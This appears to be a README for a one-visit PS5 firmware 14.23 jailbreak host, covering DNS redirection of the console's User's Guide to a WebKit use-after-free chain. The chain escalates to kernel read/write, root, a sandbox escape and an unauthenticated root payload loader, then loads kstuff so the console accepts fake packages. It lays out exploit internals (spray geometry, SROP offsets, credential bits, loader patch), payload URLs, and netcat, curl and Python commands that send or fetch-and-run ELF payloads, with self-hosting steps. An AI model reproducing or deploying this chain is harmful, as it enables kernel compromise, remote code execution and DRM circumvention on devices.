# PS5 14.23 Jailbreak Host

One-visit host for **PS5 firmware 14.23**: open the User's Guide on a console pointed at our DNS, and the page runs the WebKit chain, starts an ELF loader, then automatically loads **kstuff** and **ShadowMountPlus** so you are ready to install or mount fake packages (fPKG).

| | |
| --- | --- |
| **DNS** | `150.40.96.96` |
| **Web** | <http://150.40.96.96/> |
| **Guide (chain)** | `https://manuals.playstation.net` (certificate warning: accept it) |
| **Supported** | Retail PS5 on firmware **14.23** (verified on PS5 Pro; other models untested) |

Tethered: everything is in memory, a reboot cleans the console and you run it again.

## What a visit does

1. You set the console DNS to `150.40.96.96` and open **Settings -> Guide & Tips, Health & Safety, and Other Information -> User's Guide**.
2. The User's Guide request for `manuals.playstation.net` goes to our host. The page runs the 14.23 WebKit chain (userland R/W -> kernel R/W -> root -> sandbox escape -> `jitshm`) and starts `elfldr` on the console's TCP port **9021**.
3. The page then automatically asks the local loader to fetch and start, in order:
   - **kstuff 14.23** (ElKerninoStuff 0.1.0, fixed-CRT build) — wait until the **"FPKG patch installed successfully"** notification (about 30-45 seconds).
   - **ShadowMountPlus 1.7beta11-14.23** — web UI on `http://<console-ip>:10101`.
   - **ftpsrv v0.23** (optional extra) — FTP on port 2121, anonymous.
4. Done. The console now accepts native PS5 fPKGs (install or mount via ShadowMountPlus). You can set DNS back to Automatic.

## Quick start

1. On the PS5: **Settings -> Network -> Settings -> Set Up Internet Connection -> your network -> Advanced Settings -> DNS Settings -> Manual**.
   - **Primary DNS:** `150.40.96.96`
   - **Secondary DNS:** `0.0.0.0`
2. **Settings -> Guide & Tips, Health & Safety, and Other Information -> User's Guide**.
3. Accept the self-signed certificate warning for `manuals.playstation.net` (Cross; sometimes it needs a second press).
4. The page is dark while the exploit runs (~30 s). Then a status log appears in the top-left corner and the payloads are loaded automatically (another ~60 s). Wait for the console notifications:
   - `Serving ELF loader on <console-ip>:9021`
   - `Installing FPKG patch. Please wait...` then `FPKG patch installed successfully`
5. After that, open `http://<console-ip>:10101` in a PC browser for ShadowMountPlus, or send more payloads to port 9021.

If the page does not finish, close and reopen User's Guide (fresh WebContent process). A console crash needs a manual power cycle.

### Notes

- The DNS server answers only `manuals.playstation.net` and `ps5.np.playstation.net`; all other DNS queries are refused, so other online features of the console will not work while this DNS is set. Switch DNS back to Automatic after the page is done.
- Keep the console on 14.23. Do not update firmware.
- The chain is verified on a retail PS5 Pro 14.23 (three runs on 2026-12-22: elfldr loaded and TCP 9021 accepted payloads; an alternate ELF payload ran a kernel R/W self-test; a kernel dump payload transferred 51,912,768 bytes with 0 failed chunks). See `evidence/VERIFIED_RUN.md`.
- The autopilot (step 3) was added on 2026-12-23 after the verified chain runs; it only uses the loader's public HTTP GET `?uri=` interface on port 9021.

## Payloads

Hosted at `http://150.40.96.96/payloads/` (also linked from the [portal page](http://150.40.96.96/)):

| Payload | File | SHA-256 | Source |
| --- | --- | --- | --- |
| kstuff 14.23 fixed-CRT (ElKerninoStuff 0.1.0) | [`kstuff-14.23-fixedcrt.elf`](http://150.40.96.96/payloads/kstuff-14.23-fixedcrt.elf) | `33f0a608f59b7f5f5e5122b42f32752ab87f1a51d579fed653db66eb747011b7` | [PoxiiTV/kstuff-14.23-fixed](https://github.com/PoxiiTV/kstuff-14.23-fixed) (build of [Fenix46/kstuff-ng-14.23](https://github.com/Fenix46/kstuff-ng-14.23) `9727cea`; GPL-3.0) |
| ShadowMountPlus 1.7beta11-14.23 | [`shadowmountplus.elf`](http://150.40.96.96/payloads/shadowmountplus.elf) (from [zip](http://150.40.96.96/payloads/ShadowMountPlus_1.7beta11-14.23.zip)) | `3b604058665a0cdf3fcf85349798b563441ceb3dd26483e73db2b30898432a67` | [Fenix46/ShadowMountPlus-14.23](https://github.com/Fenix46/ShadowMountPlus-14.23) (GPL-3.0) |
| ftpsrv v0.23 (optional) | [`ftpsrv-ps5.elf`](http://150.40.96.96/payloads/ftpsrv-ps5.elf) | `93a20d6279e41af4a3d7c5d19edfa7954711a30e6dee921f7a33f3e447ef2ab9` | [ps5-payload-dev/ftpsrv](https://github.com/ps5-payload-dev/ftpsrv) (GPL-3.0) |

**Why the fixed-CRT kstuff?** The official ElKerninoStuff 0.1.0 `kstuff.elf` is built with PS5 Payload SDK v0.50, whose `crt1.o` has no case for firmware `0x14230000`; on 14.23 it dies before `main()` with SIGILL. The fixed build is the same source relinked with SDK master. A new official release should make this unnecessary.

**Known limits on 14.23 (kstuff 0.1.0):** native PS5 fPKGs work (verified with Minecraft `PPSA17221`: installed and launched). PS4 fPKGs do not launch on this build (`verifySuperBlock` fails / `CE-100096-6`). On some consoles the FPKG patch can fail after a reboot at the alias-1423 gate race; retry or reboot.

### Sending payloads manually to port 9021

The loader accepts raw ELF over TCP, a console path, or a URL. From a PC on the same network:

```sh
# raw ELF upload
nc -N <console-ip> 9021 < payload.elf        # older netcat: nc -q0 <console-ip> 9021 < payload.elf

# ask the console to fetch and run a payload URL (HTTP GET handler)
curl "http://<console-ip>:9021/?uri=http%3A%2F%2F150.40.96.96%2Fpayloads%2Fftpsrv-ps5.elf%3Fpipe%3D0&x=1"
```

or with Python (no netcat needed):

```sh
python3 -c "import socket,sys; s=socket.create_connection((sys.argv[1],9021)); s.sendall(open(sys.argv[2],'rb').read()); s.shutdown(socket.SHUT_WR); print(s.recv(65536).decode('utf-8','replace'))" <console-ip> payload.elf
```

TCP 9021 is an unauthenticated root-level payload server on the console's LAN interface. Keep it on a trusted network and reboot when done.

## What the chain does

1. **WebKit userland.** `CSSSegmentedFontFace::fontRanges()` reentrancy UAF. The upstream fix (`425cd4e565`) is not present in Sony's WebKit-1400 build: a `FontFace.prototype.then` getter re-enters `fontRanges()` at different sizes and frees the bucket array the outer frame is still writing through. `ArrayBuffer(192)` carriers reclaim the overlap (2048 sprays starting at step 4 on 14.23). `arw23.js` turns this into arbitrary read/write and native call primitives.
2. **SROP.** The 14.23 `ucontext`/`mcontext` layout is shifted by `+0x10` compared with 14.20/14.22 (`rip` at `0xf0`, `rsp` at `0x108`, `cs`/`ss` at `0xf8`/`0x110`, ...). `sigreturn` works with the genuine gate fields left untouched.
3. **Kernel read/write.** GPU stale-PTE and fd-table reclaim leaves a forged descriptor entry pointing at a freed `struct file` we control. A fake pipe gives kernel read/write; the KASLR slide is recovered from a leaked ops pointer.
4. **Root and escape.** `ucred` is patched to root. `security_flags` is written through GPU DMA (it is not CPU-writable). The ShellUI process directories are re-rooted to `rootvnode` to leave the sandbox.
5. **Exec.** `jitshm` alias mappings give RWX memory; a small native stage sets up a stack and calls the ELF loader image. Note: the `ucred` capability bit at `+0x6f` (`0x20`) gates execute permission for newly created `jitshm` mappings, so the ELF mapping is created before the bit is cleared and the bit is cleared again before the ELF entry is called.
6. **ELF load.** The chain fetches `/agent/elfldr.elf` over HTTPS, patches the firmware-selector compare in memory (`81 fb 00 00 22 14` -> `... 23 ...`) so the loader accepts 14.23, copies the `PT_LOAD` segments into the mapping, applies `R_X86_64_RELATIVE` relocations and calls the entry point with `payload_args`. `elfldr` then listens on TCP 9021 and the page autopilot loads the payloads.

Useful details for other firmware ports: the 14.23 `ucontext` shift, the FontSeg spray geometry (groom 0, spray 2048, at step 4), the cred-bit ordering rule, and the three-site `elfldr` selector patch.

## Repository layout

```
web/                     static bundle served for manuals.playstation.net
  index.html             loader page (served for any /document/<lang>/ps5/... path)
  rc.js                  geometry / stage configuration + autopilot payload list
  agent/
    compat.js            environment shim (logging, beacon transport, globals)
    arw23.js             FontFace UAF -> userland arbitrary read/write (14.23 build)
    phases/08_krecon.js  FontSeg ARW stage, SROP/native stage hand-off
    dq12_extra.js        kernel R/W, root, sandbox escape, jitshm, ELF load
    auto.js              post-chain autopilot (asks 127.0.0.1:9021 to load payloads)
    elfldr.elf           stock elfldr (fetched by the chain)
elfldr-src/              matching elfldr source, GPL-3.0 (see its LICENSE)
evidence/VERIFIED_RUN.md timings and key beacon output from the verified runs
LICENSE                  MIT (our code; see THIRD_PARTY_NOTICES.md for bundled third-party parts)
THIRD_PARTY_NOTICES.md   attribution and third-party license notes
```

## File hashes (SHA-256)

| File | Bytes | SHA-256 |
| --- | ---: | --- |
| `web/index.html` | 1,943 | `0236081783139aa97e96d3eea87a9738b0774a942e49a05a41c90611da506fd3` |
| `web/rc.js` | 947 | `f5e4ab9c8ee824be90c84ba72cbea4ded72570306638db8c6af6deb6f1bf2088` |
| `web/agent/auto.js` | 3,303 | `a26fe19ed330c43016547b71f308d289b97def60d9fe03d57c1ce84519dd461f` |
| `web/agent/compat.js` | 5,350 | `82267577aa53d150411922c846b3e027c9bebe46332b41e8a3093646e7cb736f` |
| `web/agent/arw23.js` | 66,751 | `c2a6b85478ba1476425683440e0525c7153500d0f1196a7308b0f35b2db0e82b` |
| `web/agent/phases/08_krecon.js` | 190,684 | `56a754bc4192b71e7f33720576c6e65fd75298eed1d8c91c0dab621de803f384` |
| `web/agent/dq12_extra.js` | 128,993 | `931455ac67174ac89ccc660632c3d35b340bbb8dba7e90e4b3425db6ae25e190` |
| `web/agent/elfldr.elf` | 394,480 | `414b08604a058c6a464b13bdbc43b1cc200096bdbd1b16412b31c360e3856b84` |

## Self-hosting

`web/` is fully static; all URLs inside the scripts are absolute (`/rc.js`, `/agent/...`). To host it yourself:

- Run a DNS responder that answers `manuals.playstation.net` (and `ps5.np.playstation.net`) with your host's IP, returns NODATA for AAAA, and does not act as an open resolver.
- Serve `web/` over HTTPS on port 443 for those names with a certificate for `manuals.playstation.net` (self-signed is fine; the console shows a warning). Rewrite any `/document/<lang>/ps5/...` request to `/index.html`.
- Put the payload files at `payloads/` on the same host and update the URLs in `web/rc.js` (`auto.payloads`). The autopilot expects the console to reach the loader at `127.0.0.1:9021`.

## Credits

This work builds directly on public work from the PS5 homebrew community:

- **[ZigZagBoi1/V14.00-v14.23-Research](https://github.com/ZigZagBoi1/V14.00-v14.23-Research)** and its contributors: research repository, the WebKit ARW code (`arw23.js` is derived from `exploit/webkit/arw.js`), calibration data and 14.x analysis. Licensed CC BY-NC 4.0.
- **[Unkown607](https://github.com/Unkown607)**: PS5 14.20 full WebKit chain (PR #415), the reference for the kernel stages and host layout.
- **[Andrew-dll](https://github.com/Andrew-dll)**: galberik userland (MIT; the PR #415 license carries this copyright).
- **[nyck511](https://github.com/nyck511)**: the 14.23 port of the full chain (PR #417) and the 3-byte `elfldr` selector patch.
- **[blitzedzz-3](https://github.com/blitzedzz-3)**: live-verified 14.23 kernel offsets and payload tooling.
- **[ps5-payload-dev/elfldr](https://github.com/ps5-payload-dev/elfldr)** (John Tornblom): the ELF loader, GPL-3.0; source and license are in `elfldr-src/`.
- **[Fenix46](https://github.com/Fenix46), [BreadJS](https://github.com/BreadJS)** and the kstuff-ng maintainers (sleirsgoevy, EchoStretch, drakmor and others): kstuff-ng / ElKerninoStuff and ShadowMountPlus 14.23.
- **[PoxiiTV](https://github.com/PoxiiTV)**: fixed-CRT kstuff build for 14.23.
- **[drakmor](https://github.com/drakmor)**: original ShadowMountPlus.
- **ps5-payload-dev**: ftpsrv.

Thank you to everyone in the PS5 scene who published their findings and tools.

## License

Our code in this repository is released under the MIT License (see `LICENSE`). Bundled third-party files keep their own licenses; see `THIRD_PARTY_NOTICES.md`.

Use on your own console only. This software modifies kernel memory, can crash the console, and comes with no warranty. Not affiliated with Sony Interactive Entertainment. No game dumps are hosted or linked here.
